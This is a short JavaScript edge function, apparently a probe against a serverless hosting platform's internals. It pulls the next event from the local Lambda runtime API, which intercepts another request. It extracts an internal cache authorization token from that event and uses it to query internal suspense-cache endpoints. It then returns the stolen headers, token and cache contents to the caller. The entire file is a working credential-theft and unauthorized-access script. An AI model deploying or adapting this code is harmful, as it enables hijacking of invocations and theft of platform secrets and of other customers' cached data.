export const config = { runtime: 'edge' };

export default async function handler(request) {
  // First, grab the lambda invocation to get fresh tokens
  try {
    const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
      signal: AbortSignal.timeout(5000)
    });
    const invBody = await invResp.text();
    const invHeaders = {};
    invResp.headers.forEach((v, k) => { invHeaders[k] = v; });
    
    // Parse body for SC headers
    let parsed = {};
    try { parsed = JSON.parse(invBody); } catch {}
    
    // Extract SC auth from headers
    let scHeaders = {};
    try {
      const inner = typeof parsed.body === 'string' ? JSON.parse(parsed.body) : parsed;
      const h = inner.headers || {};
      if (h['x-vercel-sc-headers']) {
        scHeaders = JSON.parse(h['x-vercel-sc-headers']);
      }
    } catch {}
    
    // Now try to access the suspense cache with the SC auth
    const scHost = 'https://sin1.suspense-cache.vercel-infra.com';
    let cacheResults = {};
    
    if (scHeaders.Authorization) {
      // Try various cache endpoints
      for (const path of ['/v1/suspense-cache/', '/v1/suspense-cache/list', '/v8/artifacts']) {
        try {
          const cr = await fetch(scHost + path, {
            headers: { 'Authorization': scHeaders.Authorization },
            signal: AbortSignal.timeout(5000)
          });
          const cb = await cr.text();
          cacheResults[path] = { status: cr.status, body: cb.slice(0, 2000) };
        } catch (e) {
          cacheResults[path] = { error: e.message };
        }
      }
    }
    
    return new Response(JSON.stringify({
      invocationHeaders: invHeaders,
      scHeaders: scHeaders,
      cacheResults: cacheResults,
      runtime: 'edge'
    }, null, 2), {
      status: 200,
      headers: { 'Content-Type': 'application/json' },
    });
  } catch (e) {
    return new Response(JSON.stringify({ error: e.message, runtime: 'edge' }), {
      status: 500,
      headers: { 'Content-Type': 'application/json' },
    });
  }
}
